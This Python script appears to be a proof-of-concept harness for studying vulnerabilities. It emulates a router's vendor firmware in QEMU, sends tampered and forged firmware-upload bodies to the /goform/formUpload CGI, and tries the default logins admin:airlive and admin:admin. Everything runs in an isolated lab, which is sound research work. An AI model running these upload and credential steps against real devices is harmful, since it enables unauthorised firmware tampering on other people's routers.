#!/usr/bin/env python3
"""B06-22 full-system run (Level 1): boot the vendor userland with the Codex-verified initramfs recipe
(Codex out/build.py: vendor tree + original /init + Debian Malta pcnet32 modules + lab/start, lab/observe),
then (a) drive the vendor lighttpd through the forwarded port with curl and (b) replay the vendor CGI inside
the guest on the real MIPS kernel (lab/replay, driven from lab/observe).

usage (cwd = lab dir that holds _work/rootfs):
    B06_RESULTS=<lab>/out/<run> python fs_run.py <build.py> <lab>/fs/start <lab>/fs/observe> <bodies dir> <out dir>
Only ever terminates the QEMU it started itself (-name B06-22-poc).
"""
import json, os, re, shlex, shutil, signal, socket, subprocess as sp, sys, time
from pathlib import Path

build_py, start, observe, bodies, out = sys.argv[1:6]
out, bodies = Path(out), Path(bodies)
out.mkdir(parents=True, exist_ok=True)
base = Path.cwd()
work = base / "_work"
for name in (Path(start).name, Path(observe).name):
    shutil.copy(start if name == "start" else observe, out / name)
BL = "multipart/form-data; boundary=----PoCboundary"
replay = ["#!/bin/sh", "# In-guest replay: run the vendor CGI exactly as lighttpd's mod_cgi would (env + body on stdin).",
          "export PATH=/bin:/sbin:/usr/bin:/usr/sbin",
          "export REQUEST_METHOD=POST REQUEST_URI=/goform/formUpload QUERY_STRING=submit-url=/tlaccept.html",
          "export CONTENT_TYPE='%s' REDIRECT_STATUS=200 GATEWAY_INTERFACE=CGI/1.1 SERVER_PROTOCOL=HTTP/1.1 REMOTE_ADDR=192.168.0.2" % BL]
for tag, body in (("tampered", "tampered.bin.body"), ("forged", "forged.bin.body")):
    shutil.copy(bodies / body, out / body)
    replay += ["echo REPLAY_BEGIN_%s; ls -l /lab/%s" % (tag, body),
               "HTTP_CONTENT_LENGTH=%d /web/cgi-bin/fmupload.cgi < /lab/%s; echo \"[cgi parent exit=$?]\"" % (
                   (bodies / body).stat().st_size, body),
               "echo REPLAY_END_%s" % tag]
(out / "replay").write_text("\n".join(replay) + "\n")
sp.run([sys.executable, build_py, "replay", "tampered.bin.body", "forged.bin.body"], check=True,
       env=dict(os.environ, B06_RESULTS=str(out)))
kernel = Path.home() / "datasets/kernels/vmlinux-4.19.0-21-4kc-malta"
ip = "192.168.0.1"


def mine():
    rows = sp.run(["pgrep", "-a", "qemu-system"], stdout=sp.PIPE, text=True).stdout.splitlines()
    return [r for r in rows if str(base) + "/" in r or "-name B06-22-" in r]


if mine():
    raise SystemExit("Another B06-22 VM is alive: %s" % mine())
with socket.socket() as s:
    s.bind(("127.0.0.1", 0))
    port = s.getsockname()[1]
console, observer = out / "console.log", out / "observer.log"
args = ["qemu-system-mipsel", "-name", "B06-22-poc", "-no-user-config", "-M", "malta", "-cpu", "24Kf", "-m", "256",
        "-accel", "tcg", "-no-reboot", "-display", "none", "-monitor", "none",
        "-kernel", str(kernel), "-initrd", str(work / "firmware.cpio.gz"),
        "-append", "console=ttyS0,115200 rdinit=/lab/start rootfstype=ramfs panic=0 loglevel=7",
        "-serial", "file:" + str(console), "-serial", "file:" + str(observer),
        "-nic", "user,model=pcnet,restrict=on,ipv6=off,net=192.168.0.0/24,host=192.168.0.2,"
                "hostfwd=tcp:127.0.0.1:{p}-{ip}:80".format(p=port, ip=ip),
        "-pidfile", str(work / "vendor.pid")]
(out / "qemu.txt").write_text(shlex.join(args) + "\n")
url = "http://127.0.0.1:%d" % port
common = ["curl", "-q", "--noproxy", "*", "--http1.1", "-sS", "--raw", "-i", "--connect-timeout", "5", "--max-time", "150",
          "-H", "Host: " + ip, "-H", "Connection: close", "-H", "Expect:", "-w", "%{http_code} %{size_download} %{time_total}\n"]
meta = dict(host_port=port, guest=ip, guest_port=80, started=time.strftime("%FT%T%z"), http_probes=[])
t0 = time.monotonic()


def curl(name, *extra):
    cmd = common + list(extra)
    (out / (name + ".cmd")).write_text(shlex.join(cmd) + "\n")
    t1 = time.monotonic()
    with (out / (name + ".txt")).open("wb") as f, (out / (name + ".stderr")).open("wb") as e:
        rc = sp.run(cmd, stdout=f, stderr=e).returncode
    data = (out / (name + ".txt")).read_bytes()
    status = data.split(b"\r\n")[0].decode("latin1") if data else "(no response)"
    r = dict(name=name, rc=rc, seconds=round(time.monotonic() - t1, 2), status=status)
    meta["http_probes"].append(r)
    print(json.dumps(r), flush=True)
    return data


def get(cred):
    return ["-u", cred, url + "/"]


def post(body, cred):
    extra = ["-u", cred] if cred else []
    return extra + ["-H", "Content-Type: " + BL, "--data-binary", "@" + str(bodies / body), url + "/goform/formUpload"]


def interrupt(*_):
    raise KeyboardInterrupt


for sig in (signal.SIGHUP, signal.SIGTERM, signal.SIGINT):
    signal.signal(sig, interrupt)
with (out / "qemu.log").open("wb") as err:
    vm = sp.Popen(args, stdin=sp.DEVNULL, stdout=err, stderr=err)
    meta["pid"] = vm.pid
    print("Started qemu pid", vm.pid, "host port", port, flush=True)
    try:
        why = "timeout"
        while time.monotonic() - t0 < 60:
            if b"READY_FOR_CURL" in (observer.read_bytes() if observer.exists() else b""):
                why = "ready"
                break
            if vm.poll() is not None:
                why = "QEMU exited"
                break
            time.sleep(0.5)
        meta["ready_after_s"] = round(time.monotonic() - t0, 2)
        print("wait result:", why, meta["ready_after_s"], flush=True)
        if why == "ready":
            curl("01_get_anon", url + "/")
            # The runtime user file is regenerated from NVRAM by the vendor config daemon during boot (it ends up
            # empty in emulation, no flash config), so neither default pair is accepted: try both, then send the
            # upload unauthenticated to show that lighttpd does not hand the request to the CGI without a login.
            for i, cred in enumerate(("admin:airlive", "admin:admin")):
                curl("02_get_%s" % cred.replace(":", "_"), *get(cred))
            curl("03_post_forged_anon", *post("forged.bin.body", None))
        while time.monotonic() - t0 < 200:
            if vm.poll() is not None:
                why = "QEMU exited"
                break
            if b"END_OBSERVE" in (observer.read_bytes() if observer.exists() else b""):
                why = "completed"
                break
            time.sleep(0.5)
        meta["reason"] = why
    finally:
        if vm.poll() is None:
            vm.terminate()
            try:
                vm.wait(8)
            except sp.TimeoutExpired:
                vm.kill()
                vm.wait()
        meta.update(exit=vm.returncode, elapsed=round(time.monotonic() - t0, 2), remaining=mine())
        (out / "run.json").write_text(json.dumps(meta, indent=2) + "\n")
        print(json.dumps({k: v for k, v in meta.items() if k != "http_probes"}), flush=True)
raw = observer.read_bytes() if observer.exists() else b""
for name, label, last in (("netstat.txt", b"NET", True), ("runtime.txt", b"RUNTIME", False), ("lighttpd.log", b"LOG", True),
                          ("mtd.txt", b"MTD", True), ("dmesg.txt", b"DMESG", True), ("replay.txt", b"REPLAY", False)):
    if label == b"LOG":
        parts = re.findall(rb"LOG_BEGIN_final ([^\n]*)\r*\n(.*?)LOG_END_final", raw, re.S)
        (out / name).write_bytes(b"".join(b"== %s ==\n%s" % (n, p) for n, p in parts))
        continue
    pat = label + rb"_BEGIN_(\w+)[^\n]*\r*\n(.*?)" + label + rb"_END_\w+"
    parts = re.findall(pat, raw, re.S)
    if parts:
        sel = parts[-1] if last else parts
        (out / name).write_bytes(b"".join(b"--- %s ---\n%s" % (n, p) for n, p in (sel if isinstance(sel, list) else [sel])))
